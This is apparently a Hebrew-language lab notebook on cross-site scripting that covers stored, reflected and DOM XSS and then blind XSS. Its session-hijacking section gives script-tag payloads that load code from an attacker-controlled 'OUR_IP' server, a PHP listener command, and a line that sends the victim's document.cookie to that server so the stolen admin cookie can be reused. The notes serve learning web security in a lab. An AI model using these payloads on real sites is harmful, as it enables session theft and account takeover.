## Stored XSS or Persistent XSS
אם ניקח את הפיילויד 
`<script>alert(window.origin)</script>
`
אחקי שאני שם אותו הוא מאוחסן בבק אנד 
ואז הוא מוחזר לכל מי שצופה באתר 
![image](https://github.com/yahav7/M/assets/74822479/c81ca421-123c-48fe-a2ae-216815a461fd)

אותו הקוד יכל להיות מוחדר בתור תגובה בפורום 
![image](https://github.com/yahav7/M/assets/74822479/ee3a500a-9dc6-4f6b-83d7-68fc0fa5fe67)

![image](https://github.com/yahav7/M/assets/74822479/8282d2fc-ccc4-4796-bc91-eb5856ba2dd8)


##  Reflected XSS
אותו פיילויד ואותה תגובה ההבדל ההעיקרי שזה לא  קבוע לעומת STORED XSS כלומר מתי שעושים רענן זה נעלם. אפשר לכיוון את זה יותר בקלות למשתמש ספציפי 


## DOM XSS Document Object Model-based Cross-site Scripting

פגיעות DOM XSS מתרחשות כאשר יישום אינטרנט מקבל נתונים מהמשתמש ומציג אותם בדף HTML ללא ניקוי נאות. אם התוקף יכול לשלוט בנתונים אלה, הוא יכול להזריק להם קוד JavaScript זדוני. כאשר הדף נטען בדפדפן, הקוד הזדוני יופעל ויוכל לבצע פעולות זדוניות, 


חיפשתי ב"בבלוג" וקיבלתי את התגובה 

![image](https://github.com/yahav7/myWebLabNote/assets/74822479/7423ffb8-cac0-439e-841f-6851ba12c1e9)

כלומר מתי שאני שולח סטרינט זה עושה את אותו במרכאות לכן אני חייב להתאים את עצמי וחייב לשבור את מעגל הסטרינג 


#  Session Hijacking
## Blind XSS Detection

מתי שמתחילים לבצע  XXS  בצורה עיוורת אנחנו צריכים דרך לראות כלומר לגדום לזה אנחנו נראה תגובה גלשהי 
בדף הזה כל מה שאני רואה זה  
![image](https://github.com/yahav7/myWebLabNote/assets/74822479/b134ce31-dae2-4b37-bb22-c2b3ee8758e9)
אז אפשר לבדוק כל שדה האם הוא מגיב לXXS אשר לעשות את זה ( לא תמיד \ תלוי בשרת)  
כדי לראות אנחנו צריכים  ליצור שרת זמני ב PHP  ולדאוג שיהיה שם את כל הקבצים שאני שולח אליהם נתונים 
`sudo php -S 0.0.0.0:PORT`

על ידי יציאת שרת זמני אצלנו ושמות  השדות לדוגמה 
`<script src="http://OUR_IP/imgurl"></script>
`
 אנחנו נראה תגובה : 

![image](https://github.com/yahav7/myWebLabNote/assets/74822479/bd9934ae-9c48-4923-934e-81544c27babb)

  ברגע שצענו את השנה הפגיע יש ליצור את ה payloud הנכון לדוגמא לכוון אותו לסקריפט 
`<script src="http://OUR_IP:PORT/script.js"></script>`

את הסקיפט אנחנו מכוונים לדף index.php אשר נמצא בסרבר שלנו  ומברשים את ה cookeie של המשתמש ADMIN \ משתמש אחר 
`new Image().src='http:///OUR_IP:PORT/index.php?c='+document.cookie;
`
מתי שמהשתמש נפל אחנו נקבל את התגובה : 
![image](https://github.com/yahav7/myWebLabNote/assets/74822479/0dd94d99-8fb7-47dc-9331-8c02e0fbd85a)


ואז אנחנו נכנס לדף  התחברות ונוסיף את זה ידנית  
![image](https://github.com/yahav7/myWebLabNote/assets/74822479/1d249025-9cff-47d6-a68c-765fe2a8d4e8)





